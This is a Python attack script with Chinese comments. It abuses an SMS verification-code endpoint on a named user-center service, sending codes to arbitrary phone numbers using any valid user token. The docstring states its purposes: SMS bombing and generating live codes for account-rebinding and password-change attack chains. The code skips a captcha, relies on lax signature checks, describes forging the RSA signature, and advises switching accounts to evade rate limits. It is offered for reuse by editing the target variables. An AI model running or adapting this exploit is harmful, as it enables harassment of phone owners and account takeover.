#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
AEGET/Tebbit 用户中心 /uc/u/verify/code —— 登录态免 GeeTest、按 body.username 对任意号码发码
用途：短信轰炸面验证 / 为改绑改密链制造实时码 / 复现证据采集
仅改 BASE / JWT / TARGETS 即可复用。
"""
import argparse, time, uuid, json, sys
import requests
requests.packages.urllib3.disable_warnings()

HDR = {
    "platform": "web",
    "version": "1.0.0",
    "lang": "en",
    "tenantId": "3",              # dev=3；白标按实际租户改
    "User-Agent": "Mozilla/5.0",
    "Content-Type": "application/x-www-form-urlencoded",
}


def headers(jwt):
    h = dict(HDR)
    h["Authorization"] = jwt
    h["asi-uuid"] = str(uuid.uuid4())
    # sign = RSA(ms) —— 实测该接口对 sign/user_info 的校验宽松，缺失亦可通；
    # 若目标收紧，按 finder 方式用前端 main.js 里的 RSA 公钥对毫秒时间戳加密填入。
    return h


def send(base, jwt, phone, country="86", judge_token="", timeout=15):
    url = base.rstrip("/") + "/uc/u/verify/code"
    data = {"username": phone, "telCountryCode": country, "judgeToken": judge_token}
    r = requests.post(url, headers=headers(jwt), data=data,
                      verify=False, timeout=timeout, allow_redirects=False)
    return r.status_code, r.content, r.text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://aeget.linkdevnetwork.com")
    ap.add_argument("--jwt", required=True, help="任意有效用户 JWT（可不属于目标号码）")
    ap.add_argument("--targets", required=True, help="逗号分隔目标手机号")
    ap.add_argument("--country", default="86")
    ap.add_argument("--count", type=int, default=1, help="每个号码发送次数")
    ap.add_argument("--interval", type=float, default=1.5)
    a = ap.parse_args()

    for phone in [x.strip() for x in a.targets.split(",") if x.strip()]:
        for i in range(a.count):
            st, body, txt = send(a.base, a.jwt, phone, a.country)
            print(f"[{phone}] #{i+1} HTTP {st} / {len(body)}B  {txt[:200]}")
            if st == 200 and b'"code":0' in body:
                print(f"    -> 已受理发码（服务端判定 success，与本人号无差异）")
            elif st == 403:
                print("    -> 403：Authorization 缺失/失效")
            elif b"invalid_username" in body:
                print("    -> invalid_username：号码或国家码格式不对")
            elif b"Too many requests" in body:
                print("    -> 配额打满（按请求者账号计，换账号而非换目标号）")
            time.sleep(a.interval)


if __name__ == "__main__":
    main()
